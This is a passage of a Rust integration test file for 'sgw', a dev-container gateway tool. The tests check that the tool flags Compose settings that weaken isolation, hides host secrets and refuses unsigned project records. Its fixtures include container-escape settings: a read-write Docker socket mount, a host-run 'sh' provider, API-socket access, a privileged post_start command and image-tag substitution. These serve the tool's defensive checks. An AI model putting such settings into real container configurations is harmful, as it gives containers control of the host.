        .env("FAKE_RUNNING_HASHES", running(&extra))
        .env("FAKE_COMPOSE_JSON_EXTRA", compose_fixture("unsafe-a.json"))
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("  + dev volumes /var/run/docker.sock:/var/run/docker.sock:rw"),
        "{stderr}"
    );
    assert!(
        log(&f).contains(&format!("-f {} config --format json", extra.display())),
        "{}",
        log(&f)
    );
    assert!(!log(&f).contains(" up -d"), "{}", log(&f));
}

/// #741 (review): a variable of the host's the project's files put in (the host's value wins
/// over .env) is asked about; one sgw's own files use is not.
#[test]
fn a_host_variable_in_the_projects_files_is_asked_about() {
    let f = fixture();
    let raw = r#"{"services":{"dev":{"environment":{"A":"${SGW_TEST_HOST_VAR}","B":"${DEVCONTAINER_ID}"}}}}"#;
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_RAW_JSON", raw)
        .env("SGW_TEST_HOST_VAR", "/home/user")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("  + (compose) host variable SGW_TEST_HOST_VAR"),
        "{stderr}"
    );
    assert!(
        !stderr.contains("host variable DEVCONTAINER_ID"),
        "{stderr}"
    );
    assert!(log(&f).contains("config --format json --no-interpolate"));
}

/// #741 (review): a project sgw has no record of on this host (one made before, or a new clone)
/// is warned about until `update --apply` records it, even when nothing changes.
#[test]
fn a_project_with_no_record_is_warned_about_until_update_apply() {
    let f = fixture();
    let p = f._tmp.path().join("norec");
    assert!(sgw(&f, &["init", p.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let _ = std::fs::remove_dir_all(f._tmp.path().join("host-config/sgw/projects"));
    let run = |args: &[&str]| {
        let out = sgw(&f, args)
            .current_dir(&p)
            .env("FAKE_WD", p.join(".devcontainer"))
            .output()
            .unwrap();
        let (o, e) = text(&out);
        (out.status.code(), o, e)
    };
    let (_, _, stderr) = run(&["check"]);
    assert!(stderr.contains("sgw has no record of writing"), "{stderr}");
    let (code, _, stderr) = run(&["update", "--apply", "--offline"]);
    assert_eq!(code, Some(0), "{stderr}");
    let (_, _, stderr) = run(&["check"]);
    assert!(!stderr.contains("sgw has no record"), "{stderr}");
}

/// #812: a project from before sgw recorded names (no record, its volumes on the host, as one
/// made by 0.2 or before PR #810) is refused at the first record of its id, by `sgw recreate`,
/// `sgw check` and `sgw verify` alike, each naming the remedy (`sgw update --apply` with nothing
/// to apply reads no id). `sgw init --reuse-volumes` over its kept .env takes its volumes over,
/// and then it goes on.
#[test]
fn a_project_from_before_names_were_recorded_takes_its_volumes_over_once() {
    let f = fixture();
    let p = f._tmp.path().join("legacy");
    assert!(sgw(&f, &["init", p.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let _ = std::fs::remove_dir_all(f._tmp.path().join("host-config/sgw/projects"));
    let vols = "gateway-data-legacy docker-store-legacy";
    let run = |args: &[&str]| {
        fresh_log(&f);
        let out = sgw(&f, args)
            .current_dir(&p)
            .env("FAKE_WD", p.join(".devcontainer"))
            .env("FAKE_VOLUME_LIST", vols)
            .output()
            .unwrap();
        let (o, e) = text(&out);
        (out.status.code(), format!("{o}{e}"), log(&f))
    };
    let refusal = "this host has no record that DEVCONTAINER_ID legacy in .devcontainer/.env is this project's";
    {
        let args = ["recreate", "--no-unlock"];
        let (code, said, log) = run(&args);
        assert_ne!(code, Some(0), "{args:?}: {said}");
        assert!(
            said.contains(refusal) && said.contains("sgw init --reuse-volumes"),
            "{args:?}: {said}"
        );
        assert!(!log.contains(" up -d"), "{log}");
    }
    for args in [&["check"][..], &["verify"][..]] {
        let (_, said, _) = run(args);
        assert!(
            said.contains(refusal) && said.contains("sgw init --reuse-volumes"),
            "{args:?}: {said}"
        );
    }
    assert!(
        !f._tmp.path().join("host-config/sgw/projects").exists()
            || !std::fs::read_to_string(record_file_of(&f, &p))
                .unwrap_or_default()
                .contains("\"devcontainer_id\": \"")
    );
    let (code, said, _) = run(&["init", "--reuse-volumes", "--yes", p.to_str().unwrap()]);
    assert_eq!(code, Some(0), "{said}");
    assert!(said.contains("volumes taken over"), "{said}");
    let (code, said, _) = run(&["update", "--apply", "--offline"]);
    assert_eq!(code, Some(0), "{said}");
    let (code, said, log) = run(&["recreate", "--no-unlock"]);
    assert_eq!(code, Some(0), "{said}");
    assert!(log.contains("BASEENV: DEVCONTAINER_ID=legacy \n"), "{log}");
}

/// #812: `sgw init --reuse-volumes` in a directory with only its .devcontainer/.env writes the
/// templates around it, as init did, after taking the volumes over.
#[test]
fn init_reuse_volumes_beside_a_lone_env_writes_the_templates() {
    let f = fixture();
    let p = f._tmp.path().join("lone");
    std::fs::create_dir_all(p.join(".devcontainer")).unwrap();
    std::fs::write(p.join(".devcontainer/.env"), "DEVCONTAINER_ID=lone\n").unwrap();
    let out = sgw(
        &f,
        &["init", "--reuse-volumes", "--yes", p.to_str().unwrap()],
    )
    .env("FAKE_VOLUME_LIST", "gateway-data-lone")
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(stdout.contains("volumes taken over"), "{stdout}");
    assert!(p.join(".devcontainer/docker-compose.yml").exists());
    assert_eq!(
        std::fs::read_to_string(p.join(".devcontainer/.env")).unwrap(),
        "DEVCONTAINER_ID=lone\n"
    );
    assert!(std::fs::read_to_string(record_file_of(&f, &p))
        .unwrap()
        .contains("\"devcontainer_id\": \"lone\""));
}

/// #812 (review): what the first start records is checked against what the running gateway
/// mounts, not only against the .env read now: dev can point .env at another project's name for
/// the first `compose up` and put it back. A record of this project's that sgw did not sign is
/// not written over.
#[test]
fn a_first_start_on_another_env_than_the_one_read_now_is_refused() {
    let f = fixture();
    let p = f._tmp.path().join("r/web2");
    assert!(sgw(&f, &["init", p.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let p = p.canonicalize().unwrap();
    let mounts = |data: &str| {
        format!(
            r#"[{{"Type":"volume","Name":"{data}","Source":"/var/lib/docker/volumes/{data}/_data","Destination":"/data","Driver":"local","Mode":"z","RW":true,"Propagation":""}}]"#
        )
    };
    let start = |mounts: &str| {
        fresh_log(&f);
        let out = sgw(&f, &["recreate", "--no-unlock"])
            .current_dir(&p)
            .env("FAKE_WD", p.join(".devcontainer"))
            .env("FAKE_MOUNTS", mounts)
            // the fake labels a mounted volume with the fixture's compose project, not web2's
            .env("FAKE_UNLABELLED", "gateway-data-web2 gateway-data-victim")
            .output()
            .unwrap();
        let (o, e) = text(&out);
        (out.status.success(), format!("{o}{e}"), log(&f))
    };
    // started on gateway-data-victim, .env (web2, this directory's own) put back since
    let (ok, said, log) = start(&mounts("gateway-data-victim"));
    assert!(!ok, "{said}");
    assert!(
        said.contains(
            "the running gateway's data is the volume gateway-data-victim, not gateway-data-web2"
        ) && said.contains("sgw down"),
        "{said}"
    );
    assert!(!log.contains(" up -d"), "{log}");
    let rec = record_file_of(&f, &p);
    let text_of = || std::fs::read_to_string(&rec).unwrap();
    assert!(
        !text_of().contains("\"devcontainer_id\": \""),
        "{}",
        text_of()
    );
    // on its own volume: recorded
    let (ok, said, _) = start(&mounts("gateway-data-web2"));
    assert!(ok, "{said}");
    assert!(text_of().contains("\"devcontainer_id\": \"web2\""));

    // a record not signed by this host's key: refused, named, and left as it is
    let q = f._tmp.path().join("r/badrec");
    assert!(sgw(&f, &["init", q.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let rec = record_file_of(&f, &q);
    let bad = std::fs::read_to_string(&rec)
        .unwrap()
        .replace("\"mac\": \"", "\"mac\": \"0");
    std::fs::write(&rec, &bad).unwrap();
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .current_dir(&q)
        .env("FAKE_WD", q.join(".devcontainer"))
        .output()
        .unwrap();
    let (o, e) = text(&out);
    assert!(!out.status.success(), "{o}{e}");
    assert!(
        e.contains(&format!(
            "this host's record of the project ({}) is not one sgw signed",
            rec.display()
        )),
        "{e}"
    );
    assert_eq!(std::fs::read_to_string(&rec).unwrap(), bad);
}

/// #812 (review): `sgw init --reuse-volumes` over a kept .env whose name has no volumes here
/// holds the name for the directory, as init does for a name it writes: another directory is
/// refused it, and this one's first start passes with the volumes it makes.
#[test]
fn init_reuse_volumes_with_none_there_holds_the_name() {
    let f = fixture();
    let p = f._tmp.path().join("h/site");
    assert!(sgw(&f, &["init", p.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    std::fs::write(p.join(".devcontainer/.env"), "DEVCONTAINER_ID=fresh-name\n").unwrap();
    let out = sgw(
        &f,
        &["init", "--reuse-volumes", "--yes", p.to_str().unwrap()],
    )
    .output()
    .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(
        stdout.contains("no volumes named fresh-name are on this host: nothing was taken over. The name is held for this directory"),
        "{stdout}"
    );
    let rec = std::fs::read_to_string(record_file_of(&f, &p)).unwrap();
    assert!(rec.contains("\"reserved_id\": \"fresh-name\""), "{rec}");
    let other = f._tmp.path().join("h/other");
    let out = sgw(
        &f,
        &["init", "--name", "fresh-name", other.to_str().unwrap()],
    )
    .output()
    .unwrap();
    let stderr = text(&out).1;
    assert!(!out.status.success(), "{stderr}");
    assert!(
        stderr.contains("the name fresh-name is this host's project at"),
        "{stderr}"
    );
    fresh_log(&f);
    let out = sgw(&f, &["recreate", "--no-unlock"])
        .current_dir(&p)
        .env("FAKE_WD", p.join(".devcontainer"))
        .env("FAKE_VOLUME_LIST", "gateway-data-fresh-name")
        .output()
        .unwrap();
    let (o, e) = text(&out);
    assert!(out.status.success(), "{o}{e}");
    assert!(log(&f).contains("BASEENV: DEVCONTAINER_ID=fresh-name \n"));
}

/// #812 (review): `sgw update --apply` that moves the pins of a project with no record and its
/// volumes on the host is refused before it writes anything, naming the one-time remedy.
#[test]
fn update_apply_on_a_project_from_before_names_were_recorded_writes_nothing() {
    let f = fixture();
    let (a, b, _, _) = own_version();
    let old = format!("{a}.{b}.0-alpha.1");
    let dir = project_at(&f, "oldproj", &old);
    let _ = std::fs::remove_dir_all(f._tmp.path().join("host-config/sgw/projects"));
    let files = [
        ".devcontainer/docker-compose.yml",
        ".devcontainer/Dockerfile",
        ".devcontainer/devcontainer.json",
    ];
    let before: Vec<String> = files
        .iter()
        .map(|p| std::fs::read_to_string(dir.join(p)).unwrap())
        .collect();
    let toml_before = std::fs::read_to_string(dir.join("sgw.toml")).ok();
    let out = sgw(&f, &["update", "--apply", "--offline"])
        .current_dir(&dir)
        .env("FAKE_WD", dir.join(".devcontainer"))
        .env(
            "FAKE_VOLUME_LIST",
            "gateway-data-oldproj docker-store-oldproj",
        )
        .output()
        .unwrap();
    let (o, e) = text(&out);
    assert!(!out.status.success(), "{o}{e}");
    assert!(
        format!("{o}{e}").contains("this host has no record that DEVCONTAINER_ID oldproj")
            && format!("{o}{e}").contains("sgw init --reuse-volumes"),
        "{o}{e}"
    );
    for (p, was) in files.iter().zip(&before) {
        assert_eq!(&std::fs::read_to_string(dir.join(p)).unwrap(), was, "{p}");
    }
    assert_eq!(
        std::fs::read_to_string(dir.join("sgw.toml")).ok(),
        toml_before
    );
}

/// The baseline with `change` made to it, as Compose would print the project's files.
fn compose_with(change: impl FnOnce(&mut serde_json::Value)) -> String {
    let mut v: serde_json::Value = serde_json::from_str(&compose_fixture("baseline.json")).unwrap();
    change(&mut v);
    v.to_string()
}

/// #741 (review): a service of the project's with a key that is not on the list of plain ones
/// is asked about: `provider:` runs a program on the host at `up`, `use_api_socket:` hands the
/// container the Docker socket. And docker is never run from the project.
#[test]
fn a_provider_or_the_api_socket_is_asked_about() {
    let f = fixture();
    let merged = compose_with(|v| {
        v["services"]["tool"] = serde_json::json!({
            "provider": {"type": "sh", "options": {"x": ["1"]}}
        });
        v["services"]["dev"]["use_api_socket"] = serde_json::json!(true);
        v["services"]["dev"]["post_start"] =
            serde_json::json!([{"command": ["id"], "privileged": true}]);
    });
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_COMPOSE_JSON", &merged)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    for l in [
        "  + tool provider options={\"x\":[\"1\"]}",
        "  + tool provider type=sh",
        "  + dev use_api_socket true",
        "  + dev post_start {\"command\":[\"id\"],\"privileged\":true}",
    ] {
        assert!(stderr.contains(l), "{l}\n{stderr}");
    }
    let log = log(&f);
    assert!(!log.contains(" up -d"), "{log}");
    assert!(!log.contains("CWD="), "{log}");
}

/// #741 (review): a value the host's environment puts in (by `${NAME}`, or a bare `NAME`), under a
/// name that does not look secret, is never shown, nor written to the gateway's database that
/// dev and the Web UI read: it is there as `(hidden <tag>)` before anyone answers.
#[test]
fn a_value_from_the_hosts_environment_is_never_shown_or_stored() {
    let f = fixture();
    let secret = "s3cr3t-from-the-host";
    let bare = "an0ther-host-value";
    let merged = compose_with(|v| {
        v["services"]["sekimore-gw"]["environment"]["UPSTREAM_HINT"] = serde_json::json!(secret);
        v["services"]["tool"] = serde_json::json!({
            "image": "example.com/tool:1",
            "network_mode": "host",
            "environment": {"PLAIN_NAME": bare}
        });
    });
    let raw = r#"{"services":{"sekimore-gw":{"environment":{"UPSTREAM_HINT":"${SGW_TEST_UPSTREAM}"}},"tool":{"environment":["PLAIN_NAME"]}}}"#;
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_COMPOSE_JSON", &merged)
        .env("FAKE_RAW_JSON", raw)
        .env("SGW_TEST_UPSTREAM", secret)
        .env("PLAIN_NAME", bare)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("  + sekimore-gw environment UPSTREAM_HINT=(hidden "),
        "{stderr}"
    );
    assert!(
        stderr.contains("  + (compose) host variable PLAIN_NAME"),
        "{stderr}"
    );
    assert!(
        stderr.contains("  + (compose) host variable SGW_TEST_UPSTREAM"),
        "{stderr}"
    );
    let log = log(&f);
    assert!(log.contains("approvals observe "), "{log}");
    for v in [secret, bare] {
        assert!(!stdout.contains(v) && !stderr.contains(v), "{v}: {stderr}");
        assert!(!log.contains(v), "{v} reached docker: {log}");
    }
}

/// #741 (review): files changed between the check and `up`, and put back before the check after
/// it, are caught: what runs was not made from them.
#[test]
fn files_swapped_while_up_ran_fail_the_recreate() {
    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env(
            "FAKE_CONFIG_HASHES",
            "sekimore-gw aaa\nsekimore-github ccc\n",
        )
        .env("FAKE_RUNNING_HASHES", "sekimore-gw\taaa\t\t\t\n")
        .env(
            "FAKE_RUNNING_HASHES_LATER",
            "sekimore-gw\tzzz\t\t\t\ndev\tdrifted\t\t\t\n",
        )
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(
            "a running container was not made from the compose files as they are now (sekimore-gw)"
        ),
        "{stderr}"
    );
    // the same, made from these files: nothing said
    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_CONFIG_HASHES", "sekimore-gw aaa\n")
        .env("FAKE_RUNNING_HASHES_LATER", "sekimore-gw\taaa\t\t\t\n")
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
}

/// #741 (review): the approvals' image is run by its registry's digest, never pulled at every
/// check; one with no such digest (built or tagged here) is pulled once, and never run as it is.
#[test]
fn the_approvals_image_without_a_registry_digest_is_never_run() {
    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "unsafe-a.json")
        .env("FAKE_NO_DIGEST", "1")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("has no digest of its registry's on this host"),
        "{stderr}"
    );
    let log = log(&f);
    assert!(
        log.contains("pull --quiet ghcr.io/amakata/sekimore-gw:0.3.2-beta.6"),
        "{log}"
    );
    assert!(oneshot_line(&log, "list").is_none(), "{log}");
    assert!(oneshot_line(&log, "observe").is_none(), "{log}");
}

/// #741 (re-review): a project's service that builds an image under the name sgw's files run
/// the gateway from (`image:` or `build.tags`, with `pull_policy: build`) replaces the gateway's
/// image at the next `up`: asked about.
#[test]
fn an_image_by_the_name_of_sgws_is_asked_about() {
    for (what, tool) in [
        (
            "  + tool image ghcr.io/amakata/sekimore-gw:0.3.2-beta.6",
            serde_json::json!({
                "image": "ghcr.io/amakata/sekimore-gw:0.3.2-beta.6",
                "build": {"context": "/home/user/proj/gw", "dockerfile": "Dockerfile"},
                "pull_policy": "build",
                "networks": {"internal-net": {}}
            }),
        ),
        (
            "  + tool build tags ghcr.io/amakata/sekimore-gw:0.3.2-beta.6",
            serde_json::json!({
                "image": "example.com/tool:1",
                "build": {"context": "/home/user/proj/gw",
                          "tags": ["ghcr.io/amakata/sekimore-gw:0.3.2-beta.6"]},
                "networks": {"internal-net": {}}
            }),
        ),
    ] {
        let f = fixture();
        let merged = compose_with(|v| v["services"]["tool"] = tool);
        let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
            .env("FAKE_COMPOSE_JSON", &merged)
            .output()
            .unwrap();
        let (stdout, stderr) = text(&out);
        assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
        assert!(stderr.contains(what), "{what}\n{stderr}");
        assert!(!log(&f).contains(" up -d"), "{}", log(&f));
    }
    // and pull_policy, wherever
    let f = fixture();
    let merged = compose_with(|v| v["services"]["dev"]["pull_policy"] = serde_json::json!("build"));
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_COMPOSE_JSON", &merged)
        .output()
        .unwrap();
    assert!(
        text(&out).1.contains("  + dev pull_policy build"),
        "{}",
        text(&out).1
    );
}

/// #741 (re-review): a gateway (or sidecar) running from an image its registry did not give, one
/// built or tagged on this host, fails verify and the check after `recreate`.
#[test]
fn a_gateway_from_an_image_built_here_fails() {
    let item = "compose: settings that weaken isolation are approved on the host (#741)";
    let f = fixture();
    let out = unsafe_cmd(&f, &["verify"], "baseline.json")
        .env("FAKE_RUNNING_IMAGES", "sekimore-gw\tcid123\ndev\tcid123\n")
        .env("FAKE_BUILT_HERE", "1")
        .output()
        .unwrap();
    let said = text(&out).0;
    assert!(
        said.contains(
            "FAIL: running, but not made from the compose files as they are now: sekimore-gw (its image did not come from its registry: built or tagged on this host)"
        ),
        "{said}"
    );
    assert!(!said.contains(&format!("OK   {item}")), "{said}");
    assert!(!said.contains("dev (its image"), "{said}");
    // pulled from its registry: nothing said
    let f = fixture();
    let out = unsafe_cmd(&f, &["verify"], "baseline.json")
        .env("FAKE_RUNNING_IMAGES", "sekimore-gw\tcid123\n")
        .output()
        .unwrap();
    assert!(
        text(&out).0.contains(&format!("OK   {item}")),
        "{}",
        text(&out).0
    );
    // after recreate
    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_RUNNING_IMAGES", "sekimore-gw\tcid123\n")
        .env("FAKE_BUILT_HERE", "1")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("its image did not come from its registry"),
        "{stderr}"
    );
}

/// #741 (re-review): a host value with a quote or a backslash in it, in a setting shown as JSON
/// (where it is escaped), is hidden all the same.
#[test]
fn a_host_value_with_a_quote_is_hidden_in_json_too() {
    let f = fixture();
    let secret = r#"q"uo\te-from-host"#;
    let merged = compose_with(|v| {
        v["services"]["sekimore-gw"]["logging"] =
            serde_json::json!({"driver": "json-file", "options": {"tag": secret}});
    });
    let raw =
        r#"{"services":{"sekimore-gw":{"logging":{"options":{"tag":"${SGW_TEST_QUOTED}"}}}}}"#;
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        // the fake prints it with printf %b, which takes one backslash of two
        .env("FAKE_COMPOSE_JSON", merged.replace('\\', "\\\\"))
        .env("FAKE_RAW_JSON", raw)
        .env("SGW_TEST_QUOTED", secret)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(stderr.contains("(hidden "), "{stderr}");
    let log = log(&f);
    for form in ["q\"uo", "q\\\"uo", "uo\\te", "uo\\\\te"] {
        assert!(!stderr.contains(form), "{form}: {stderr}");
        assert!(!log.contains(form), "{form} reached docker: {log}");
    }
}

/// #741 (final review): before `up`, the tags sgw's services run must be their registry's: a
/// Rebuild that did not go through sgw can leave an image built here under the gateway's tag.
/// Pulled when not; nothing is done when the pull does not put it back.
#[test]
fn the_gateways_tag_is_the_registrys_before_up() {
    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_NO_DIGEST_UNTIL_PULL", "1")
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    let said = log(&f);
    let pulled = said
        .find("pull --quiet ghcr.io/amakata/sekimore-gw:0.3.2-beta.6")
        .expect(&said);
    assert!(pulled < said.find(" up -d").expect(&said), "{said}");

    let f = fixture();
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_NO_DIGEST", "1")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(
            "ghcr.io/amakata/sekimore-gw:0.3.2-beta.6 has no digest of its registry's on this host"
        ),
        "{stderr}"
    );
    assert!(!log(&f).contains(" up -d"), "{}", log(&f));
}

/// #741 (final review): a host value with spaces in a string command is split into words by
/// Compose; it is hidden whole all the same.
#[test]
fn a_host_value_split_into_a_commands_words_is_hidden() {
    let f = fixture();
    let merged = compose_with(|v| {
        v["services"]["sekimore-gw"]["command"] =
            serde_json::json!(["--x=alpha", "bravo", "charlie-end"]);
    });
    let raw = r#"{"services":{"sekimore-gw":{"command":"--x=${SGW_TEST_SPLIT}-end"}}}"#;
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_COMPOSE_JSON", &merged)
        .env("FAKE_RAW_JSON", raw)
        .env("SGW_TEST_SPLIT", "alpha  bravo charlie")
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains("  + sekimore-gw command \"--x=(hidden "),
        "{stderr}"
    );
    assert!(stderr.contains(")-end"), "{stderr}");
    let log = log(&f);
    for w in ["alpha", "bravo", "charlie"] {
        assert!(!stderr.contains(w), "{w}: {stderr}");
        assert!(!log.contains(w), "{w} reached docker: {log}");
    }
}

/// The overlays Dev Containers writes for dev, as it writes them (VS Code on a Mac, a compose
/// with features): its build with features, and its entrypoint, labels and `vscode` volume.
fn dev_containers_overlays(dir: &Path, project: &Path) -> (PathBuf, PathBuf) {
    std::fs::create_dir_all(dir).unwrap();
    let build = dir.join("docker-compose.devcontainer.build-1796603289480.yml");
    std::fs::write(
        &build,
        format!(
            "services:\n  'dev':\n    build:\n      dockerfile: /var/folders/sk/x/T/devcontainercli/container-features/0.91.0-1796603289479/Dockerfile-with-features\n      args:\n        - BUILDKIT_INLINE_CACHE=1\n        - _DEV_CONTAINERS_BASE_IMAGE=dev_container_auto_added_stage_label\n      context: {}\n",
            project.join(".devcontainer").display()
        ),
    )
    .unwrap();
    let features = dir.join(
        "docker-compose.devcontainer.containerFeatures-1796603383225-0d3c5e8a-1111-2222-3333-444455556666.yml",
    );
    std::fs::write(
        &features,
        format!(
            "services:\n  'dev':\n    entrypoint: [\"/bin/sh\", \"-c\", \"echo Container started\\n\\\n      trap \\\"exit 0\\\" 15\\n\\\n      exec \\\"$$@\\\"\\n\\\n      while sleep 1 & wait $$!; do :; done\", \"-\"]\n    labels:\n      - devcontainer.local_folder={}\n      - devcontainer.config_file={}/.devcontainer/devcontainer.json\n    volumes:\n      - vscode:/vscode\nvolumes:\n  vscode:\n    external: true\n",
            project.display(),
            project.display()
        ),
    )
    .unwrap();
    (build, features)
}

/// #741 (operator's check): a stack Dev Containers made lists its own overlays in the gateway's
/// labels. What they add (a Dockerfile with features in a temporary directory, the `vscode`
/// volume) is not the project's: `recreate` after a Rebuild asks nothing, run after run. A file
/// by the same name in the project is read as any other.
#[test]
fn dev_containers_own_overlays_ask_nothing() {
    let f = fixture();
    let data = f
        ._tmp
        .path()
        .join("Library/Application Support/Code/User/globalStorage/ms-vscode-remote.remote-containers/data/docker-compose");
    let (build, features) = dev_containers_overlays(&data, &f.project);
    // what Compose says once they are read: dev's build and the vscode volume
    let overlaid = compose_with(|v| {
        v["services"]["dev"]["build"]["dockerfile"] = serde_json::json!(
            "/var/folders/sk/x/T/devcontainercli/container-features/0.91.0-1796603289479/Dockerfile-with-features"
        );
        v["services"]["dev"]["volumes"]
            .as_array_mut()
            .unwrap()
            .push(serde_json::json!({"type": "volume", "source": "vscode", "target": "/vscode"}));
        v["volumes"]["vscode"] = serde_json::json!({"name": "vscode", "external": true});
    });
    let labels = |extra: &[&Path]| {
        let mut l = vec![
            f.project
                .join(".devcontainer/docker-compose.yml")
                .display()
                .to_string(),
            f.project
                .join(".devcontainer/docker-compose.relay.yml")
                .display()
                .to_string(),
        ];
        l.extend(extra.iter().map(|p| p.display().to_string()));
        l.join(",")
    };
    for run in 0..2 {
        let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
            .env("FAKE_CONFIG_FILES", labels(&[&build, &features]))
            .env("FAKE_COMPOSE_JSON_OVERLAY", &overlaid)
            .output()
            .unwrap();
        let (stdout, stderr) = text(&out);
        assert!(out.status.success(), "run {run}: {stdout}{stderr}");
        assert!(!stderr.contains("weaken isolation"), "run {run}: {stderr}");
        let log = log(&f);
        assert!(
            !log.lines()
                // the check's reads (every profile on); listing the sidecars reads all
                .any(|l| l.contains("docker-compose.devcontainer.")
                    && l.contains("--profile *")
                    && l.contains("config --format json")),
            "{log}"
        );
        // the stack is still brought up with them
        assert!(
            log.lines()
                .any(|l| l.contains(" up -d") && l.contains(&build.display().to_string())),
            "{log}"
        );
        fresh_log(&f);
    }
    // the same name in the project: read, and asked about
    let (inside, _) =
        dev_containers_overlays(&f.project.join(".devcontainer/docker-compose"), &f.project);
    let out = unsafe_cmd(&f, &["recreate", "--no-unlock"], "baseline.json")
        .env("FAKE_CONFIG_FILES", labels(&[&inside]))
        .env("FAKE_COMPOSE_JSON_OVERLAY", &overlaid)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr
            .contains("  + dev volumes vscode {\"external\":true,\"name\":\"vscode\"}:/vscode:rw"),
        "{stderr}"
    );
}

// ---- #780: the stack's files against the template sgw wrote here ------------------------------

/// 0.3.1's compose files, as that release wrote them.
const COMPOSE_031: &str = include_str!("../templates/history/0.3.1/docker-compose.yml");
const RELAY_031: &str = include_str!("../templates/history/0.3.1/docker-compose.relay.yml");

/// The real docker, when it has Compose (found before the fake goes first on PATH). These tests
/// read the files with it, as sgw does; without it they are skipped, or fail when
/// `SEKIMORE_E2E_REQUIRED` is set, as CI and `mise run ci` set it.
fn real_docker() -> Option<PathBuf> {
    let docker = std::env::var("PATH")
        .unwrap_or_default()
        .split(':')
        .map(|d| Path::new(d).join("docker"))
        .find(|p| p.is_file())
        .unwrap_or_else(|| PathBuf::from("docker"));
    let ok = Command::new(&docker)
        .args(["compose", "version"])
        .output()
        .is_ok_and(|o| o.status.success());
    if !ok {
        if std::env::var("SEKIMORE_E2E_REQUIRED").is_ok() {
            panic!("no docker compose to read the files with");
        }
        eprintln!("skipped: no docker compose here");
    }
    ok.then_some(docker)
}

/// The project as `sgw init` of this version writes it, with this host's record of it.
fn init_here(f: &Fixture) {
    std::fs::remove_dir_all(f.project.join(".devcontainer")).unwrap();
    let out = sgw(f, &["init", f.project.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", text(&out).1);
    std::fs::write(
        f.project.join(".devcontainer/.env"),
        "DEVCONTAINER_ID=sample\n",
    )
    .unwrap();
}

/// 0.3.1's old layout (no compose.local.yml) over the project, its docker-compose.yml
/// `compose`, and sgw.toml as 0.3.1 wrote it: one `version`, and 0.3.1's files' shas.
fn project_031(f: &Fixture, compose: &str) {
    let dc = f.project.join(".devcontainer");
    std::fs::write(dc.join("docker-compose.yml"), compose).unwrap();
    std::fs::write(dc.join("docker-compose.relay.yml"), RELAY_031).unwrap();
    let _ = std::fs::remove_file(dc.join("compose.local.yml"));
    let _ = std::fs::remove_file(dc.join("docker-compose.plugins.yml"));
    std::fs::write(
        dc.join("Dockerfile"),
        "FROM ghcr.io/amakata/sgw-devcontainer-base:0.3.1\n",
    )
    .unwrap();
    std::fs::write(dc.join(".env"), "DEVCONTAINER_ID=sample\n").unwrap();
    std::fs::write(
        f.project.join("sgw.toml"),
        format!(
            "# Written by sgw init and sgw update. Do not edit.\nversion = \"0.3.1\"\n\n\
             [files]\n\".devcontainer/docker-compose.relay.yml\" = \"{}\"\n\
             \".devcontainer/docker-compose.yml\" = \"{}\"\n",
            sha(RELAY_031),
            sha(COMPOSE_031)
        ),
    )
    .unwrap();
}

/// `sgw --no-tty <args…>` on the project, its files read by the real Compose.
